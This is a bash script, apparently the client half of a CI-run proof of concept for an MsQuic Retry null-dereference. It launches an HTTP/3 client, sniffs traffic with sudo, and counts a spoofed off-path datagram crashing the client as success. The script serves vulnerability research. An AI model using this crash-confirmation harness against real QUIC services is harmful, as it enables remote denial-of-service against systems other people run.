#!/usr/bin/env bash
set -Eeuo pipefail
ROOT="security-research/msquic-v2-retry-null-deref"
RESULTS="$GITHUB_WORKSPACE/msquic-internet-results/client"
APP="$ROOT/bin/Release/net10.0/MsQuicRetryE2E.dll"
mkdir -p "$RESULTS"
export DOTNET_ROLL_FORWARD=LatestPatch
export DYLD_LIBRARY_PATH="$MSQUIC_LIB_DIR${DYLD_LIBRARY_PATH:+:$DYLD_LIBRARY_PATH}"
ulimit -c unlimited || true
python3 "$ROOT/public-quic-stun-target.py"

PEER_IP="$(python3 -c 'import json;print(json.load(open("msquic-internet-results/client/server.json"))["server_ip"])")"
PEER_PORT=443
sudo -E python3 "$ROOT/public-quic-sniffer.py" "$PEER_IP" "$PEER_PORT" 0.0.0.0 45678 >"$RESULTS/sniffer.log" 2>&1 &
SNIFFER_PID=$!
cleanup(){ set +e; kill "$SNIFFER_PID" 2>/dev/null; wait "$SNIFFER_PID" 2>/dev/null; }
trap cleanup EXIT
sleep 1

QUIC_REMOTE_IP="$PEER_IP" QUIC_LOCAL_PORT=45678 dotnet "$APP" public-h3-client "$RESULTS/client-connected" >"$RESULTS/client.log" 2>&1 &
CLIENT_PID=$!
echo "CLIENT_PID=$CLIENT_PID"
for _ in $(seq 1 90); do
  if [ -s "$RESULTS/client-connected" ]; then break; fi
  if ! kill -0 "$CLIENT_PID" 2>/dev/null; then
    echo "FAIL: MsQuic client exited before HTTP/3 connection"
    cat "$RESULTS/client.log"
    exit 1
  fi
  sleep 1
done
test -s "$RESULTS/client-connected" || { echo "FAIL: MsQuic client did not establish QUIC"; cat "$RESULTS/client.log"; exit 1; }
python3 - "$RESULTS/client-ready.json" "$RESULTS/mapping.json" <<'PY'
import json,pathlib,sys
mapping=json.load(open(sys.argv[2]))
pathlib.Path(sys.argv[1]).write_text(json.dumps({"connected":True,"peer":f'{mapping["peer_ip"]}:{mapping["peer_port"]}',"client":f'{mapping["client_public_ip"]}:{mapping["client_public_port"]}',"local_port":mapping["local_port"]},indent=2)+"\\n")
PY
python3 "$ROOT/nettest-coord.py" publish "client-ready.json" "$RESULTS/client-ready.json"

set +e
wait "$CLIENT_PID"
RC=$?
set -e
echo "CLIENT_EXIT=$RC" | tee "$RESULTS/client-exit.txt"
sleep 1
cleanup
trap - EXIT
cat "$RESULTS/client.log"
cat "$RESULTS/sniffer.log" || true
cat "$RESULTS/spoof-received.txt" || true

if [ -s "$RESULTS/spoof-received.txt" ] && { [ "$RC" -eq 139 ] || [ "$RC" -eq 134 ]; }; then
  echo "PASS: exact spoofed peer datagram reached QUIC client and client crashed"
  exit 0
fi
echo "FAIL: no confirmed off-path MsQuic crash"
exit 1
